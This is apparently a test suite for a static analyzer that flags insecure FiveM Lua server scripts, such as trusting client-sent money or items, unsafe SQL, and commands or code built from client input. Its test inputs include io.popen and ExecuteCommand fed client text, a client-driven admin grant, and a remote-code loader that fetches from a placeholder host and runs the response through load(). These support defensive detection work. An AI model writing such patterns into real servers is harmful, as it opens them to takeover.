'use strict';
// Run with: npm test
// Every file in fixtures/vulnerable must raise its expected rule on the expected line.
// Every file in fixtures/safe must raise nothing.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const { analyzeSource, parseManifest, RULES } = require('../src/analyzer');

const FIX = path.join(__dirname, 'fixtures');
const read = (dir, f) => fs.readFileSync(path.join(FIX, dir, f), 'utf8');
const run = (dir, f) => analyzeSource(read(dir, f), f);

// file -> [rule, line]
const VULNERABLE = {
  'money.lua': ['money-from-client', 4],
  'item.lua': ['item-from-client', 4],
  'job.lua': ['job-from-client', 4],
  'command.lua': ['code-from-client', 2],
  'sql.lua': ['sql-unsafe', 2],
  'trigger.lua': ['trigger-any-event', 2],
  'metadata.lua': ['metadata-from-client', 4],
  'entity.lua': ['client-picks-entity', 2],
  'player.lua': ['client-picks-player', 4],
  'coords.lua': ['client-coords-check', 4],
  'reward.lua': ['unguarded-reward', 4],
  'callback.lua': ['money-from-client', 4],
  'esx.lua': ['money-from-client', 4],
  'ox.lua': ['item-from-client', 2],
  'helper.lua': ['money-from-client', 4],
  'whitelist_free.lua': ['unguarded-reward', 7],
  'reward_player_check.lua': ['unguarded-reward', 5],
};

test('every fixture file has an expectation', () => {
  const files = fs.readdirSync(path.join(FIX, 'vulnerable')).sort();
  assert.deepEqual(files, Object.keys(VULNERABLE).sort());
});

for (const [file, [rule, line]] of Object.entries(VULNERABLE)) {
  test(`vulnerable/${file} -> ${rule}`, () => {
    const r = run('vulnerable', file);
    assert.equal(r.error, null, `parse error: ${r.error}`);
    const hit = r.findings.find(f => f.rule === rule);
    assert.ok(hit, `expected ${rule}, got: ${r.findings.map(f => f.rule).join(', ') || 'nothing'}`);
    assert.equal(hit.line, line);
    assert.equal(hit.sev, RULES[rule].sev);
  });
}

for (const file of fs.readdirSync(path.join(FIX, 'safe'))) {
  test(`safe/${file} -> no findings`, () => {
    const r = run('safe', file);
    assert.equal(r.error, null, `parse error: ${r.error}`);
    assert.deepEqual(r.findings.map(f => `${f.rule}@${f.line}`), []);
  });
}

test('escrow-encrypted files are skipped', () => {
  const r = analyzeSource('FXAP\x00\x01binary', 'escrow.lua');
  assert.equal(r.encrypted, true);
  assert.equal(r.findings.length, 0);
});

test('fxmanifest: server, shared and client files are told apart', () => {
  const m = parseManifest([
    "fx_version 'cerulean'",
    "game 'gta5'",
    "server_scripts { 'server/main.lua', '@oxmysql/lib/MySQL.lua' }",
    "client_script 'client.lua'",
    "shared_script 'config.lua'",
  ].join('\n'));
  assert.deepEqual(m.server, ['server/main.lua']);
  assert.deepEqual(m.shared, ['config.lua']);
  assert.deepEqual(m.client, ['client.lua']);
});

// ---------- numbers and permission checks clear code-from-client ----------
const rules = src => analyzeSource(src, 't.lua').findings.map(f => `${f.rule}@${f.line}`);
const ev = body => `RegisterNetEvent('t:run', function(target, msg)\n${body}\nend)\n`;

test('tonumber / math.floor / math.tointeger values cannot inject command or SQL text', () => {
  assert.deepEqual(rules(ev("    ExecuteCommand('kick ' .. tonumber(target))")), []);
  assert.deepEqual(rules(ev("    ExecuteCommand(('setbucket %s 1'):format(math.floor(target)))")), []);
  assert.deepEqual(rules(ev("    local id = math.tointeger(target)\n    ExecuteCommand('kick ' .. id)")), []);
  assert.deepEqual(rules(ev("    MySQL.query('SELECT * FROM users WHERE id = ' .. tonumber(target))")), []);
});

test('text that is not turned into a number is still flagged', () => {
  assert.deepEqual(rules(ev("    ExecuteCommand('say ' .. tostring(msg))")), ['code-from-client@2']);
  assert.deepEqual(rules(ev("    ExecuteCommand('kick ' .. tonumber(target) .. ' ' .. msg)")), ['code-from-client@2']);
});

test('an early-return permission check, or a permission block, clears code-from-client', () => {
  assert.deepEqual(rules(ev("    if not IsPlayerAceAllowed(source, 'cmd') then return end\n    ExecuteCommand(msg)")), []);
  assert.deepEqual(rules(ev("    if IsPlayerAceAllowed(source, 'cmd') == false then return end\n    ExecuteCommand(msg)")), []);
  assert.deepEqual(rules(ev("    if IsPlayerAceAllowed(source, 'cmd') then\n        ExecuteCommand(msg)\n    end")), []);
});

test('a permission check after the call, or one that does not return, does not clear it', () => {
  assert.deepEqual(rules(ev("    ExecuteCommand(msg)\n    if not IsPlayerAceAllowed(source, 'cmd') then return end")), ['code-from-client@2']);
  assert.deepEqual(rules(ev("    if not IsPlayerAceAllowed(source, 'cmd') then print('no') end\n    ExecuteCommand(msg)")), ['code-from-client@3']);
  assert.deepEqual(rules(ev("    if IsPlayerAceAllowed(source, 'cmd') then print('ok') end\n    ExecuteCommand(msg)")), ['code-from-client@3']);
});

// ---------- one finding per line ----------
test('two rules on one line give one finding, the most specific, naming the other', () => {
  const a = analyzeSource(ev("    ExecuteCommand('add_principal identifier.' .. target .. ' group.admin')"), 'a.lua');
  assert.deepEqual(a.findings.map(f => f.rule), ['unchecked-admin-grant']);
  assert.match(a.findings[0].message, /Also on this line: client text runs as a command or code\./);
  assert.equal(a.handlers[0].findings.length, 0); // the dropped code-from-client is gone from the handler too

  const blob = Buffer.from("print('fake')\n".repeat(50)).toString('base64');
  const b = analyzeSource(`PerformHttpRequest('https://example.invalid', function(_, body)\n    load('${blob}' .. body)()\nend)\n`, 'b.lua');
  assert.deepEqual(b.findings.map(f => f.rule), ['remote-code-load']);
  assert.match(b.findings[0].message, /Also on this line: hidden code is run\./);

  const c = analyzeSource(ev('    io.popen(msg)'), 'c.lua');
  assert.deepEqual(c.findings.map(f => f.rule), ['code-from-client']);
});

test('every rule has a title and a valid severity', () => {
  for (const [id, r] of Object.entries(RULES)) {
    assert.ok(r.title, `${id} has no title`);
    assert.ok(['error', 'warning'].includes(r.sev), `${id} has bad severity ${r.sev}`);
  }
});
